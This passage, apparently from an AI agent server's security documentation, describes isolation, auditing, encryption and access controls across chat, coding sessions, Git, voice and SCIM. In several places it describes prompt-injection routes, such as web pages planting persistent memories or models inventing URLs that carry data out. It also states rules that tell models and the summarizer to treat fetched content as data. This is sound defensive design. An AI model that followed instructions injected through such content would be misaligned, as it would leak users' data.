  and scanned PDF pages for chat models that can't take them, and its
  reading is stored sealed with the file. A cloud vision model never reads
  files from a chat with a local model (`providers[].local`) unless
  `chat.vision.cloud_for_local` is on. Scanned PDFs are the one place an
  external program touches an upload: `pdftoppm` (poppler-utils) renders one
  page at a time, in a private temporary folder, with a minimal environment
  (no API keys), a one-minute limit and a capped output size; set
  `read_scanned_pdfs: false` to never run it. Each reading is audited as
  `chat.vision` (kind, pages, outcome; never the content) and counts toward
  the user's token budget.
* **Reading web pages.** Only URLs the user wrote in the conversation, or on
  hosts in `chat.web_fetch.allowed_hosts`, are read; a model can't make up a
  URL that carries conversation data out. Pages the user links are read before
  the model runs, for every model (up to 3 per message); models that call
  tools can also use `web_fetch` within the same rule, and an unlisted URL
  needs the user's click. The fetcher dials public addresses only (checked on
  every connection, redirects included), ports 80/443/8080/8443, no proxy, no
  keep-alive, size and time limits. Errors shown to users and models never
  include this server's network details. Page text is framed as untrusted
  data and cut to fit the model's context window. Only the host is audited.
* **Memory.** Memories are given to every model; users add them (or save a
  message with **Remember**), and models that call tools may propose them.
  A model can't save or delete a memory in an answer that read web content,
  so a page can't plant instructions that persist into later chats, and
  text that looks like a credential is refused. Every change is visible in
  the chat and audited with who made it.

### Session sharing, plans and the queue
* Sharing is **read-only and explicit**: the owner (or an admin) adds users by
  email. Guests can read the transcript, events, plan, changes and diffs,
  outputs and context usage. Every write, workspace file and archive download
  and the share list return 404 to guests, as does any session they can't
  read, so ids can't be probed. Environment omits the owner's instructions,
  project memory and verify commands for guests.
* Access is checked on every request against `session_shares`, so revoking
  (or a guest leaving) takes effect immediately; deleting a session deletes
  its shares. A session can be shared with at most 50 users, and
  `session.share` / `session.unshare` are audited.
* Sharing reveals whether an email address has an account on the server to
  any operator. Treat account existence as visible inside the deployment.
* Queued messages run as the **session owner**, through the same path as a
  direct message: the owner's role, rate limits, daily budget and
  concurrent-run cap apply. Only a cleanly finished turn starts the next
  message; after a failure or Stop the queue waits for a person. At most 20
  messages wait per session, and `session.queue` is audited.
* The **effort** level is a closed set: only levels the administrator lists
  for the model (themselves checked against a fixed per-provider list) are
  accepted, by the API on create and update and again by the runner before
  each model call. Higher effort costs more tokens; it still counts against
  the owner's daily token budget. Guests can't change it, and changes are in
  the `session.update` audit entry.
* The plan is model output. `update_plan` input is validated (50 steps of up
  to 300 bytes, three statuses), rendered as text, and never executed.

### Teams
* A team share (`team_shares`) is checked on every request together with
  shares by name, and gives exactly the same read-only access. Leaving a
  team, unsharing or deleting the team takes effect on the next request;
  deleting an item deletes its team shares, and purging a user removes their
  memberships.
* People share only with teams they are in; administrators with any. Any
  other team id answers 404, so team ids and names can't be probed. Only
  administrators manage teams and give skills to teams, because skills
  steer every member's models. A chat project shared with a team exposes
  its instructions and files, never the owner's chats, and members can't
  start chats in it.
* A team linked to an SSO group takes its members from the verified ID
  token's groups claim at each sign-in; hand edits are refused. If Entra ID
  leaves the claim out because the user has too many groups (`_claim_names`),
  memberships are left unchanged and a warning is logged, rather than
  treating the user as in no groups. Group changes apply at the next
  sign-in; disable the user to cut access at once. Changing a team's group
  removes every member, so hand-added people never linger in a linked team.
* Team names and SSO groups are administrative labels and are not
  encrypted at rest. Membership changes, team shares and SSO syncs are
  audited (`team.*`).

### SCIM provisioning
* Off by default; while off, `/scim/v2` answers 404. It is authenticated
  only by its own bearer token from `scim.token_env` (at least 32
  characters, checked at start-up), compared in constant time. API keys and
  session cookies don't work there, and the SCIM token works nowhere else.
  Failed attempts share a per-IP rate limit, then get 429.
* The token can create, change, disable and delete accounts, and with
  `scim.role_mapping` it decides roles, admin included: treat it like an
  admin credential, serve SCIM over TLS only, and map a group to admin only
  if that group is as tightly controlled in the identity provider.
  `auth.bootstrap_admin_emails` always stay admins.
* `active: false` disables the account and revokes its tokens at once;
  every role change through SCIM revokes them too. DELETE only schedules
  deletion (`retention.deletion_grace_days`), so a mistaken deprovisioning
  can be restored; accounts waiting for deletion are invisible to SCIM.
* SCIM sees and changes only emails, names, external ids, the active flag
  and group membership, never chats, sessions or other content. Email
  changes keep emails unique (409 otherwise); an account already bound to an
  SSO identity stays bound to it, so changing its email can't hand it to a
  different identity. Unknown attributes are ignored, filters are limited to
  `eq`, pages to 200 results, groups to 50,000 members, and group requests
  to 8 MiB.
* Every change is audited with the actor `scim` (`scim.*`, `team.sync`,
  `user.delete` with `via: scim`).

### Subagents
* `run_subagent` starts a helper loop inside the same run: same sandbox,
  workspace, user, role and session policy. Its tool set is a subset of the
  session's (tools turned off for the session or project stay off), and
  read-only subagents get only read-only tools and no Git tools, so the
  ones that run in parallel can't race on files. Unknown or withheld tools
  fail as unknown; subagents can't start subagents.
* Every tool call a subagent makes goes through the same policy decision,
  approval gate (marked as a subagent's), audit and output limits as the
  main agent's. Unattended runs deny approvals for subagents too.
* A subagent only gets the task text the main agent writes, not the
  conversation; its report comes back as an ordinary tool result (data, not
  instructions). Models are limited to those the user's role may use that
  call tools; their tokens count against the user's daily budget.
* Bounded by `agent.subagents.max_per_run`, `max_iterations` (the last
  call has no tools), `timeout` and the run's own timeout and cancellation.
  Project subagent definitions are validated (names, sizes, known tools,
  models the editing user may use).

### Search by meaning (embeddings)
* Off by default. With `embeddings.provider` set, text is sent only to that
  provider's configured address, with the same transport rules as models
  (https unless loopback or `allow_insecure_http`).
* Only users whose role is in `embeddings.allowed_roles` (empty = all) have
  their content indexed or their searches embedded; others get keyword
  search and nothing of theirs is sent. Changing roles or disabling a user
  removes their vectors on the next clean-up; deleting a user removes them
  at once.
* Chats and coding sessions on a local model, and those chats'
  attachments, are only sent to a local embedding model unless
  `embeddings.cloud_for_local` is set. A chat whose model is unknown counts
  as local.
* Vectors are stored in the `embeddings` table, sealed with
  `encryption.key_env` like other user data and re-sealed by
  `harness-server reencrypt`. Rows hold a SHA-256 of the embedded text, not
  the text. Vectors can leak something about the text they came from, so
  they are treated as user content. Search results are loaded through the
  owner checks, so only the caller's own items come back.
* Project-file passages are given to the model inside a
  `<project_excerpts>` block marked as untrusted data, and
  `search_project_files` results are ordinary tool results.
* Embedding requests have per-request timeouts, batch and passage limits
  (`batch_size`, `max_chunks`) and are counted in the usage report; one
  replica indexes at a time and pauses after failures.

### Voice
* Off until `voice.transcription`, `voice.speech` or
  `voice.browser_recognition` is set; `voice.disabled` turns all of it off.
  Audio goes only to the configured provider's address, with the same
  transport rules as models, no redirects and per-request timeouts. Provider
  error bodies are never logged or returned.
* Recordings (`POST /v1/voice/transcriptions`) must be an allowed audio type
  whose bytes start with a known audio signature, at most `max_bytes`; at
  most 8 are held in memory at once. They are never written to disk, logged
  or stored, and the buffer is cleared after the request. The transcript is
  returned to the user's message box, not sent anywhere else.
* The sensitive-data guard can't check audio. Text read aloud by a server
  voice model passes the caller's policy first (masked values become
  placeholders, blocked ones are withheld).
* A cloud audio model is refused for conversations with a local model unless
  its `cloud_for_local` is set (the client names the model; it must be one
  the caller may use). The UI never offers browser recognition for local
  models, and only asks for it after warning that most browsers send audio
  to their maker; device read-aloud uses on-device voices (`localService`)
  only.
* Speech responses are returned with the type the server asked for, only
  after the bytes look like audio, with `Cache-Control: no-store`,
  `nosniff` and a sandbox CSP. The UI plays them from `blob:` URLs
  (`media-src blob:`).
* The UI's `Permissions-Policy` allows the microphone (`microphone=(self)`)
  only while voice input can be used, and never in the sandboxed diagram
  frame. Transcription needs session:run:own; both routes honour
  `allowed_roles`, the daily token budget and monthly budgets, and are
  rate limited like every API call.

### Image generation
* Off until `images.provider` or `images.type` is set. Requests go only to
  the configured provider or `images.base_url`, with the same transport
  rules as models (no credentials in URLs, plain http only to loopback
  unless `allow_insecure_http`), per-request timeouts and no redirects.
* Prompts pass the caller's sensitive-data policy (masked values become
  placeholders, blocked ones are withheld). A cloud image model is not
  offered, as a tool or through the Image button, for chats with a local
  model unless `images.cloud_for_local` is set; `allowed_roles` limits who
  may use it, and requests honour the daily token budget and monthly budgets.
* Answers are size-capped before they are read. Only base64 image data is
  accepted: URL answers are refused rather than fetched, so a backend can't
  point the server at an internal address. Each picture must be PNG, JPEG or
  WebP by its bytes, within `max_bytes` and 8192 pixels a side. ComfyUI
  pictures are fetched only from the configured server, with file names that
  can't leave its folders.
* ComfyUI workflows are an administrator's file, checked at startup (API
  format, known placeholders only). Placeholders are filled inside the
  decoded JSON in one pass, so a prompt can't add nodes, change other values
  or bring in another placeholder.
* Pictures are stored as chat attachments: sealed at rest, readable by the
  chat's owner and the users it is shared with, served with `nosniff` and a
  sandbox CSP, exported with the user's data and deleted with the chat. They
  are not sent back to chat models.
* Provider responses (which can echo the prompt) are never returned to users
  or logged; users see generic messages and the log gets the HTTP status.
  `chat.image.generate` audits each request without the prompt.

### Deep research in Chat
* Off until `chat.research.enabled`; needs web search and page reading, and
  `allowed_roles` limits who may use it.
* Nothing is searched until the user has seen and started the plan. The
  plan's searches go to the search service as written (not through the
  guard's masking), so a plan whose searches the user's sensitive-data
  policy flags is refused with 422. Follow-up searches the model asks for
  between rounds are made from the notes on web pages only (never the
  chat's files), and any the policy flags are not run.
* Only `http(s)` search results are read, at most 3 per site, through the
  chat page reader: public addresses only, no cookies or credentials,
  size and time limits. Each search and page read is audited.
* Pages and files are framed as untrusted data and the model gets no tools,
  memories or code in research. The report is written from the notes only.
  Citations that don't name a source read are removed, Markdown links to
  anything but a page read are unlinked, pictures are dropped, and the list
  of sources is written by the server.
* Every model call goes through the guard, the token budget and team
  budgets; `max_concurrent`, `parallel` and the depth's limits and timeout
  bound the work. `chat.research` audits each run without its question,
  notes or report.

### Chat assistants
* An assistant is visible only to its owner, its co-editors, members of the
  teams it is shared with and, once approved, the organization. Private and
  team assistants are not listed or readable by administrators; the admin
  API only serves assistants waiting for approval or shared with the
  organization, and opening one is audited (`assistant.review_view`).
* Sharing with the organization needs an administrator's approval, and so
  does every later change, kept as a draft (spec and file states) while
  everyone keeps the approved version. Approval must name the SHA-256 of the
  exact spec and file set the administrator reviewed, so a change made after
  they looked is refused (409) instead of slipping through.
* Users of an assistant read its instructions and knowledge file names, not
  file contents, which are shown only to the owner, co-editors and reviewing
  administrators. Instructions, drafts, review notes and files are sealed at
  rest (`assistants`, `assistant_files`); knowledge file embeddings are stored
  under the owner and use only local embedding models when the assistant is
  fixed to a local model.
* Instructions and files are checked by the sensitive-data guard when saved.
  In prompts the assistant's instructions follow the server's rules (which
  win when they conflict) and knowledge files are framed as reference
  material whose instructions are never followed; tags can't be closed from
  inside them.
* The server enforces, on every answer, compaction and context estimate:
  access to the assistant (refused once it is no longer shared with the
  chat's owner), hidden modes, the fixed model (also for roles that may not
  use it: refused), and the MCP tool and skill lists (calls to other MCP tools
  are refused as unknown tools; the user's own role limits still apply).
* Only roles in `chat.assistants.create_roles` make or edit assistants; only
  the owner shares, publishes, adds co-editors or deletes. Every change is
  audited (`assistant.*`) without instructions or file contents. When a user
  is deleted, assistants they shared with the organization pass to the
  deleting administrator; the rest are deleted with their files, editors and
  shares.

### Code execution in Chat
* Off until `chat.code.enabled`, and refused unless `sandbox.mode` is
  docker, kubernetes or firecracker (`local`, which has no isolation, only
  with `chat.code.allow_unsandboxed`, for development). The server doesn't
  start when the code sandbox can't be set up, so it never runs less isolated
  than configured; with Kubernetes, the sandbox namespace needs a
  default-deny egress NetworkPolicy.
* Runs never get a network, whatever `sandbox.network` says, and get the
  sandbox's read-only root, dropped capabilities, non-root user and limits.
  The code is written to a file in the workspace; the command line is a
  fixed string, so code is never parsed by a shell on the host.
* Each run gets a fresh workspace under `sandbox.workspace_root/.code-runs`
  holding only the answering user's chat's files (attachments on the
  answer's branch and files earlier runs saved), within
  `max_workspace_bytes`. It is deleted after the run; workspaces left by a
  server that stopped mid-run are deleted at the next start.
* Files a run leaves are found with a walk that doesn't follow links, read
  through an `os.Root` confined to the workspace (a file swapped for a link
  after the walk is refused), capped in depth, number and size, and stored as
  sealed attachments of the answer. Only files whose bytes are PNG, JPEG or
  WebP are served as pictures; everything else downloads as
  `application/octet-stream` with `nosniff` and a sandbox CSP. Hidden files
  and folders are never kept.
* Output given to the model is capped and goes through the sensitive-data
  guard like any model input. With `approval: always` the chat's owner
  approves each run's code first. Sandbox errors are logged, not shown.
  `chat.code.run` audits each run without its code, output or files.
* The `sandbox-analysis` image installs its Python packages from a lock file
  with hashes and binary wheels only, runs as a non-root user and is scanned
  in CI and at release.

### Git repositories
* Off by default, and refused at start-up without `encryption.key_env`:
  each user's access and refresh tokens are sealed per row and column, never
  returned by the API, never written to logs or the audit trail, and left out
  of data exports.
* The token never enters the sandbox. The server clones, fetches and pushes
  itself with a pure-Go Git client (the images have no `git` binary), so a
  hostile workspace can't read it from a credential helper, a remote URL or
  the environment.
* Only https to the configured host is possible: the client's file, ssh and
  git transports are removed, and every request is checked against the
  host's scheme and hostname before the token is attached. Remotes are built
  in memory, so `.git/config` URL rewrites (`insteadOf`, `pushurl`) and extra
  remotes in the workspace are ignored; alternates and a symlinked `.git` or
  `HEAD` are refused, and the workspace is opened through `os.Root`, so
  symlinks can't point the server outside it. Each operation has a byte
  budget (`git.max_repo_bytes`) and a deadline (`git.timeout`).
* Clones take one branch without tags into a staging directory outside the
  workspace, then move in; a workspace that already has `.git` is refused.
* Pushes go only to `git.branch_prefix` + a session branch that didn't exist
  before the session's first push, as fast-forwards, never forced. The
  default branch and other branches can't be written. Both writing tools
  need approval or a rule that names them, and every push and pull request is
  audited with the commit.
* Hosts are configured by the admin only (https, or http on loopback);
  `allowed_repos` limits which repositories can be cloned, listed or set as a
  project default. API calls to the host are pinned to its web and API
  hostnames, size-capped and time-limited, and their errors are shown without
  URLs or tokens.
* App sign-in uses PKCE and a random state whose hash is stored, used once,
  expires after 10 minutes, and must come back to the same user and the same
  browser (a cookie scoped to the callback path). OAuth tokens are refreshed
  shortly before they expire, with compare-and-set so concurrent refreshes
  don't lose a token. Disconnecting revokes the grant at the host where the
  host supports it; deleting a user deletes their Git connections.

### Model reasoning
* Claude's reasoning blocks are stored with the session's messages so they
  can be replayed, but are stripped from `GET /v1/sessions/{id}/messages` and
  from events: owners and guests never receive them. They are opaque to the
  harness (encrypted or summarized by the provider) and are only ever sent
  back to the same provider format that produced them (Anthropic Messages
  `thinking` blocks to `anthropic`/`vertex-claude`, Converse
  `reasoningContent` to `bedrock`). On Bedrock only signed or redacted
  reasoning is kept; unsigned reasoning is dropped rather than stored.

* Reasoning that local and OpenAI-compatible models return in plain text
  (`reasoning_content`, `reasoning`, Ollama's `thinking`, or a leading
  `<think>` block) is stored as a display-only `thought` block, encrypted at
  rest like the rest of the message. Owners and guests see it, as they see
  the reply. It is never sent to any model, including the one that wrote it,
  and doesn't count toward the context window. It is capped at 64 KB per
  reply (256 KB while streaming, after which the call fails).

### Model providers
* A provider's `base_url` must be https unless it is a loopback address.
  Plain http to another host is refused at startup unless the provider sets
  `allow_insecure_http: true`, and the server then logs a warning: prompts,
  code, tool output and the API key would cross that network in clear text.
  `allow_insecure_http` is refused with an https URL so it can't linger
  unnoticed. URLs with credentials, a query or a fragment are refused (keys
  come from `api_key_env`), as is a loopback URL on the harness's own port.
* Model discovery (`GET /v1/admin/providers/{name}/models`) needs
  `users:manage`, contacts only that provider's configured address, has a
  15-second limit and a bounded response, and is audited as
  `provider.list_models`. Returned ids are capped at 1000, deduplicated, and
  dropped if they contain control characters or exceed 256 characters; the
  UI shows them as text only. A failing provider's reply body is not passed
  back, only its HTTP status. Provider listings never include API keys or
  their variable names.
* Fallback models (`models[].fallbacks`) answer only when the chosen model's
  provider is down (retryable errors, timeouts, refused connections) and
  before any answer text was streamed. Rejected keys, bad requests and
  cancellations never fall back, so a fallback can't be used to get around a
  provider's refusal. At start-up the server refuses a fallback that is
  open to a role the model isn't (no role escalation through an outage) and
  a cloud fallback on a local model unless the model sets
  `fallback_to_cloud: true`, so conversations kept on your own hardware
  don't leave it silently. Fallback requests go through the sensitive-data
  guard, are logged and counted, and the user is told which model answered.

### Change tracking
* Baselines are stored under `<workspace_root>/.baselines/<session id>`,
  outside every sandbox mount (Docker mounts only the session directory;
  Kubernetes uses a per-session `subPath`), so the agent can't edit the
  record of what it changed.
* The walk skips symlinks and special files, and is bounded (1 MiB per stored
  file, 256 MiB and 20,000 entries per session). Beyond the limits, files are
  compared by size and modification time only.
* Diffs are computed server-side with a bounded LCS and only for paths that
  pass the same validation as workspace downloads.

### Scheduled runs
* A scheduled run is **unattended**: by default any tool call that needs
  approval is denied (and audited as `tool.denied`), and the agent is told it
  was refused. Owners can opt into waiting for approval per schedule.
* Before each run the owner is re-checked: a disabled user, lost permission,
  a model they can no longer use or a deleted target session disables the
  schedule with an error.
* A minimum interval (`scheduler.min_interval`, 15 minutes by default) and a
  per-user cap limit load; runs count against the normal rate limits, token
  budgets and concurrent-run cap.
* Each due time fires once across replicas (compare-and-swap on the next run
  time); missed runs fire once, not once per missed slot.

### Email notifications
* Off unless `mail.smtp_host` is set. The SMTP connection must use TLS
  (`starttls`, the default, or implicit `tls`) and the certificate is verified
  against the system roots. With `starttls`, a server that doesn't offer
  STARTTLS is refused, so the upgrade can't be stripped. `tls: none` is
  accepted only for a relay on a loopback address. The password (from
  `mail.password_env`) is sent with AUTH PLAIN only over TLS.
* Emails contain fixed wording and a link to `server.public_url` (which must
  be https), never prompts, messages, tool input, file contents, session or
  schedule names or error text, so encrypted data is never sent in the clear
  by email. They go only to the affected user's own address.
* The outbox (`mail_outbox`) stores only the user id, the kind and the id of
  the session, schedule or user concerned: no address and no text. When an
  email is due, the server re-checks that the user still exists and isn't
  disabled, hasn't turned that email off, and that it still applies (approval
  still pending, share not revoked, schedule still failed, invited user hasn't
  signed in). Otherwise it is skipped.
* Recipients must be a bare address that parses to itself, and subjects are
  fixed, so headers and SMTP commands can't be injected through an email
  address. Messages are marked `Auto-Submitted: auto-generated`.
* Abuse limits: at most `mail.max_per_user_hour` emails per user per hour
  (default 20), one approval email per session every 15 minutes, one failure
  email per schedule an hour, and approval emails wait two minutes so a user
  who is watching isn't emailed. The admin test email always goes to the
  calling admin's address, once every 30 seconds per server.
* Logs and the audit log record only the failing stage and SMTP reply code,
  never the server's reply text, which can echo addresses.
* Anyone who can share a session can make the harness email another user
  (rate-limited as above). The email names neither the sender nor the session.

### Usage and metrics
* The usage report (`GET /v1/admin/usage`, **Admin → Usage**, `harness usage`)
  shows per-user token totals and needs `users:manage`. It holds counts only:
  no prompts, answers or file names. CSV cells that a spreadsheet would run as
  a formula (starting with `=`, `+`, `-`, `@`, tab or carriage return) are
  prefixed with `'`.
* Prometheus metrics are off by default. When on, they listen on
  `metrics.addr`, apart from the UI and API, and serve only `GET /metrics`.
  The server refuses to start if that address is reachable from other hosts
  and `metrics.token_env` is unset; the token must be at least 16 characters
  and is compared in constant time. With `server.tls_cert_file` set, metrics
  use TLS too; otherwise terminate TLS in front if the token crosses a network.
* Metric labels are route patterns (never paths with ids), configured
  provider names and model ids, tool names and fixed outcome words. Tool names
  a model made up are counted as `unknown`, and each metric keeps at most
  2,000 label sets, so neither a model nor a client can grow memory without
  bound. Metrics never carry user names, emails, ids, prompts or paths.

### Monthly budgets
* Team budgets and `budgets.default_monthly` are checked before every model
  call in Chat and Code (subagents and scheduled runs included) and before a
  session message or queued message starts a run. Someone in several teams is
  stopped by any team that is over its budget.
* Spending is estimated from this month's recorded usage and the models'
  current `price`s, read at most every 30 seconds per replica, so concurrent
  requests can go slightly over a limit. Changing a price changes past
  spending too. Unpriced models don't count.
* If spending can't be read, model calls are refused (fail closed).
* Setting a team budget needs `users:manage` and is audited as `team.budget`;
  reaching `budgets.warn_at` and running out are audited as
  `budget.warning` and `budget.exceeded`.

### Deleting users, export and retention
* Deleting a user (`DELETE /v1/admin/users/{id}`, `users:manage`) disables the
  account and revokes its tokens and sign-in sessions in the same request,
  then stops its running sessions and chats. Admins can't delete themselves.
  While a deletion is pending the account can't be re-enabled or given a new
  role; it must be restored first.
* After the grace period every replica's janitor erases the user's rows and
  their workspaces and library files on disk. Each step is idempotent, so a
  purge cut off half way is finished on the next pass. The audit log is kept
  as the record of what happened; it names the user by id.
* Removing a coding session now removes its workspace directory too (through
  `os.Root`, so a crafted id can't reach outside the workspace root).
* The export (`GET /v1/me/export`) contains only rows the caller owns, read
  with their own user id; nothing shared with them and no workspace files.
  Every name in the zip is cleaned (no `..`, slashes, drive letters or control
  characters), library files are decrypted for the owner only, and
  formula-like cells in `usage.csv` are prefixed with `'`. One export runs at
  a time per user and at most one every 5 minutes, which bounds the cost of a
  stolen session. Each export is audited with counts.
* Retention limits are off by default. Running sessions, sessions waiting for
  approval or cancelling, sessions held by a live lease and sessions a
  schedule runs in are never removed; chats still answering are skipped.
  `audit_days` can't be under 30, so a mistake can't wipe the recent log.

### Audit
Logins (including failures), API key create and revoke, session
create/update/run/queue/cancel/delete/share/unshare, changes marked reviewed, workspace uploads
and downloads, approval decisions, policy denials, project, library and
schedule changes, scheduled runs, sandbox network access, sensitive data
masked, withheld or refused (never the value), MCP servers that
connect late, re-encryption runs, notification settings, test emails,
user changes, SCIM provisioning, deletions, purges, data exports and retention clean-ups all go to `audit_log` with
actor, target, IP and timestamp. The full list is in the admin help.

## Context view and compaction

* `GET /v1/sessions/{id}/context` and `GET /v1/chats/{id}/context` report
  token estimates per category and itemize tools, MCP tools, skills,
  memories and project files by **name and size only**: never the text of a
  prompt, memory or file. A session's view follows the session's read
  access; a chat's is for its owner only (not for people it is shared with,
  nor administrators). Tools are listed only as the owner's role is offered
  them.
* Compaction summaries are written by the session's or chat's own model,
  through the same sensitive-data guard, fallback and budgets as any call,
  and usage is recorded against the user. The summarizer is told that text
  from pages, files and tool results is data and not to carry instructions
  from it into the summary. In Chat the summary is given to the model inside
  the first user message, never in the system prompt.
* Summaries are sealed at rest like messages (`chat_summaries.summary` is
  re-encrypted by key rotation) and deleted with their chat.
* `POST …/compact` is limited to the owner (and administrators for Code
  sessions), refuses while a turn or answer is running (409), and is audited
  as `session.compact` / `chat.compact` with token counts only.
* A per-session or per-chat compaction point can only be lower than
  `agent.compaction_ratio` (never below 0.3), so users can't push a session
  closer to the window's limit than the administrator allows.

## Known limitations / roadmap
* Notification emails are delivered at least once: if a replica dies after
  the SMTP server accepted a message but before recording it, another
  replica may send it again.
* Rate limits are shared across replicas only with the `redis` or `database`
  backend; `memory` is per replica. If Redis or the database is unreachable,
  requests are rejected (HTTP 503) by default; set `rate_limit.fail_closed:
  false` to allow them instead, favouring availability over enforcement.
* SQLite is for a single node. Use Postgres or MySQL for multiple replicas.
* MySQL ignores inline `REFERENCES`. The store deletes child rows explicitly
  when a session is deleted.
* Encryption at rest (`encryption.key_env`) does not cover workspace files,
  user emails and names, or structural fields (ids, models, schedules' cron
  and time zone, timestamps, sizes). Use encrypted volumes and database
  encryption for those. With encryption on, search covers only each user's
  newest 2,000 sessions, messages, projects and library items.
* Sandbox network access (`network: proxy`) filters by host name and port,
  not by URL path or content: an allowed host is fully usable, including for
  uploads. Allow only hosts you'd let the agent send workspace data to.
  Firecracker sandboxes support `network: none` or `proxy`, not `bridge`.
